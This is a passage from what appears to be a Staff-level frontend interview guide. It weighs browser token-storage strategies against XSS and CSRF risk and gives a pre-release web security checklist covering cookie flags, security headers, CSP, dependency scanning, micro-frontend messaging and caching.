- `postMessage`: always validate `event.origin` against an allowlist and parse message schema.
- Never use `"*"` as `postMessage` target origin for sensitive messages.
- CSP in MFE: one policy covers all remotes — requires org-level governance, not per-team management.

---

## Q11) How do you reason about token architecture trade-offs in a Staff-level interview?

The framing matters more than the answer. There is no storage strategy that eliminates all risk — each shifts the threat profile. The interview question is testing whether you understand threat modeling, not whether you know a magic "secure" answer.

Start by defining the threat model: What is our XSS attack surface? Do we load third-party scripts? What is our expected session lifetime? Are we on a single domain or split across subdomains? What data does this app handle and what is the impact of session theft? Only after scoping the threat model does a storage choice become justifiable.

| Strategy | XSS Risk | CSRF Risk | Notes |
|---|---|---|---|
| `localStorage` JWT | High — any JS can read it | Low — not auto-sent | Avoid unless XSS surface is fully controlled and CSP is strict |
| HttpOnly session cookie | Low — not JS-readable | Medium — auto-sent cross-site | Requires `SameSite` + CSRF tokens |
| HttpOnly + `SameSite=Lax` | Low | Low-Medium | Good default for most apps |
| HttpOnly + `SameSite=Lax` + CSRF token | Low | Low | Recommended production baseline |
| In-memory + refresh cookie | Very Low | Low | High-security; requires refresh flow engineering |
| BFF (server-side token storage) | Very Low | Very Low | Strongest; highest operational complexity |

A strong Staff-level answer: "I'd scope our threat model first — what's our XSS surface, do we have third-party scripts, what's the sensitivity of the data? For most production apps I'd default to HttpOnly + SameSite=Lax + CSRF token validation on all mutating endpoints, plus a strict CSP. If we handle particularly sensitive data (financial, health), I'd advocate for the BFF pattern to remove tokens from the browser entirely. I'd validate this design against an explicit threat model and get sign-off from security rather than choosing it purely on convention."

### Staff-level note
In a real system design interview or architecture review, also address token revocation: JWTs are stateless and cannot be individually revoked without a server-side denylist (which adds latency and statefulness that defeats some JWT benefits). For sensitive applications, short-lived access tokens (15 minutes) with opaque refresh tokens stored in an HttpOnly cookie give you revocation capability via the refresh endpoint without checking a denylist on every request. This is often the most important practical trade-off that separates a Staff-level answer from a mid-level one.

### Quick recall
- No perfect answer — define threat model before choosing a storage strategy.
- Default production baseline: HttpOnly + SameSite=Lax + CSRF token.
- BFF for high-security requirements: tokens never reach the browser.
- JWT revocation: stateless JWTs cannot be revoked without a server-side denylist — keep them short-lived.
- Memory storage for high-security SPAs: lost on refresh, requires HttpOnly refresh cookie flow.

---

## Q12) What does a pre-release security checklist cover at Staff level?

A checklist prevents the obvious misses and creates a shared vocabulary for what "secure" means at release. At Staff level, you own the process that makes the checklist happen automatically — not the manual review itself.

**Authentication and session management:**
- [ ] Auth cookies: `HttpOnly`, `Secure`, `SameSite` flags set correctly on all session-class cookies
- [ ] Refresh tokens stored at restricted path with `SameSite=Strict`
- [ ] CSRF tokens enforced on all state-mutating API endpoints (including JSON APIs)
- [ ] Token expiry and rotation configured correctly; refresh token family invalidation on reuse
- [ ] BFF or HttpOnly cookie — no JWTs in `localStorage` for sensitive applications

**Transport and headers:**
- [ ] HTTPS enforced everywhere; no mixed content
- [ ] HSTS with `includeSubDomains`; preload submitted for production domain
- [ ] CSP configured, tested in report-only, then enforced; `report-uri` active
- [ ] `frame-ancestors` / `X-Frame-Options` set
- [ ] `X-Content-Type-Options: nosniff` present
- [ ] `Referrer-Policy: strict-origin-when-cross-origin` present
- [ ] `Permissions-Policy` restricts unneeded browser APIs

**XSS and injection:**
- [ ] No `dangerouslySetInnerHTML` without DOMPurify or equivalent sanitizer
- [ ] No dynamic `href`/`src` construction from user input without scheme validation
- [ ] CSP `script-src` does not include `unsafe-inline` or `unsafe-eval`
- [ ] Trusted Types configured (or on roadmap) for DOM sink safety
- [ ] No `eval()`, `new Function()`, `setTimeout(string)` in application code

**Dependencies:**
- [ ] `npm audit` / Snyk scan clean at high/critical severity
- [ ] Lockfile committed and verified (`npm ci` in CI)
- [ ] SRI hashes on all externally-hosted scripts and stylesheets
- [ ] Module federation shared dependencies use `strictVersion: true`
- [ ] No secrets in client bundle (scan for API keys, passwords in build output)

**MFE-specific:**
- [ ] All `postMessage` listeners validate `event.origin` against an allowlist
- [ ] Remote entry URLs verified — only load from approved CDN domains
- [ ] CSP covers all remote origins; validated in staging with CSP report-only

**Caching:**
- [ ] Static assets use content-hashed filenames + `Cache-Control: immutable`
- [ ] HTML entry point: `Cache-Control: no-cache`
- [ ] Auth cookies not accidentally cached by CDN (`Cache-Control: private` or `no-store`)
- [ ] Sensitive API responses: `Cache-Control: no-store`

### Staff-level note
The most durable version of this checklist is not a document — it is automated gates. Security headers should be verified by an integration test that hits your staging environment and fails CI if any header is missing. `npm audit` severity threshold should be a CI step. The CSP `report-uri` endpoint should feed a dashboard with alerting. Treat each checklist item as a future automation project, not a recurring manual review burden. Security as process, not event.

### Quick recall
- Cookie flags, CSRF tokens, and token storage are the highest-value authentication checks.
- CSP, HSTS, and headers are high-value, low-cost — apply at CDN layer.
- `npm audit` + lockfile in CI: automated supply chain gate.
- SRI: every externally hosted script needs a hash.
- `postMessage` origin validation: required for all MFE communication.
- Automate checklist items as CI gates — manual review is the fallback, not the system.
